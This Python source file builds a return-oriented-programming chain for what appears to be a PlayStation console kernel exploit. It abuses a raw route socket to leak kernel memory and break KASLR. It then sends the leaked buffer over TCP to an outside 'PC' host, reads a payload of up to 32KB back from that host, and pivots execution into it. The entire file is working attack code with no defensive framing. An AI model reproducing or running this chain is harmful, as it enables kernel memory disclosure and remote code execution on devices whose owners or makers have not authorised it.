"""KASLR leak: route socket trick to leak kernel base, then load payload."""
from rop import *


def build_kaslr_leak(N, LC, LK_base, base, conn_fd_addr, payload_dest):
    """KASLR leak → send leak to PC → read payload payload → pivot to it.

    conn_fd_addr: where the exploit stored the TCP conn_fd (BUF+0x1000).
    payload_dest: where to read payload into (BUF+0x40000).
    Uses memcpy to load conn_fd into write/read fd slots.
    Shares the RTM write/read buffer to save space.
    Must fit in 1280 bytes.
    """
    r = Rop(N, LC, LK_base, base)

    # ── Route socket via raw LK_SOCKET syscall ──
    # LK_SOCKET(domain, type, proto) — 3 args only, no Sony wrapper
    r.pop_rdi(AF_ROUTE)   # domain = 17
    r.pop_rsi(SOCK_RAW)   # type = 3
    r.pop_rdx(0)          # protocol = 0
    r.call_lk('socket')

    s_w = r.store_slot()
    s_r = r.store_slot()

    # write(route_fd, rtm_buf, 0x237)
    t_w = r.target()
    r.pop_rdi(0)
    rsi_w = r.pos() + 8
    r.pop_rsi(0)
    r.pop_rdx(0x1EF)
    r.call_lk('write')

    # usleep(100ms) — let kernel process the route lookup
    r.sleep(100000)

    # read(route_fd, rtm_buf, 0x237) — same buffer
    t_r = r.target()
    r.pop_rdi(0)
    rsi_r = r.pos() + 8
    r.pop_rsi(0)
    r.pop_rdx(0x1EF)
    r.call_lk('read')

    r.link(s_w, t_w); r.link(s_r, t_r)

    # sendnotif("KASLR OK")
    notif1 = r.pos() + 8
    r.pop_rdi(0)
    r.call_n(N_SENDNOTIF)

    # ── memcpy conn_fd → tcp_write fd slot ──
    r.nop()  # align memcpy to even index
    mcpy1_dst = r.pos() + 8
    r.pop_rdi(0)              # dst (patched below)
    r.pop_rsi(conn_fd_addr)   # src = where payload stored conn_fd
    r.pop_rdx(8)
    r.call_n(N_PLT_MEMCPY)

    # ── memcpy conn_fd → tcp_read fd slot ──
    r.nop()
    mcpy2_dst = r.pos() + 8
    r.pop_rdi(0)
    r.pop_rsi(conn_fd_addr)
    r.pop_rdx(8)
    r.call_n(N_PLT_MEMCPY)

    # ── write(conn_fd, rtm_buf, 0x237) → send full leak buffer to PC ──
    tcp_w_fd = r.target()
    r.pop_rdi(0)              # fd (patched by memcpy1)
    rsi_send = r.pos() + 8
    r.pop_rsi(0)              # → rtm_buf (leaked data)
    r.pop_rdx(0x1EF)
    r.call_lk('write')

    # ── usleep(5s) → ensure TCP delivers full payload ──
    r.sleep(5000000)

    # ── read(conn_fd, payload_dest, 0x8000) → payload (up to 32KB) ──
    r.nop()
    tcp_r_fd = r.target()
    r.pop_rdi(0)              # fd (patched by memcpy2)
    rsi_recv = r.pos() + 8
    r.pop_rsi(0)              # → payload_dest (payload destination)
    r.pop_rdx(0x8000)
    r.call_lk('read')

    # pivot to payload
    pivot_base = r.pos() + 8
    r.pop_rdi(0)
    r.pivot()

    # ── Patch memcpy destinations ──
    r.set(mcpy1_dst, r.addr(tcp_w_fd))
    r.set(mcpy2_dst, r.addr(tcp_r_fd))

    # ── Data section ──
    rtm_off = r.place(build_rtm_get())
    msg1_off = r.place(b'KASLR OK\x00')

    # Patch data references
    r.set(rsi_w, r.addr(rtm_off))
    r.set(rsi_r, r.addr(rtm_off))
    r.set(rsi_send, r.addr(rtm_off))
    r.set(notif1, r.addr(msg1_off))
    r.set(rsi_recv, payload_dest)
    r.set(pivot_base, payload_dest)

    return r.build(auto_ending=False)  # pivots to payload chain
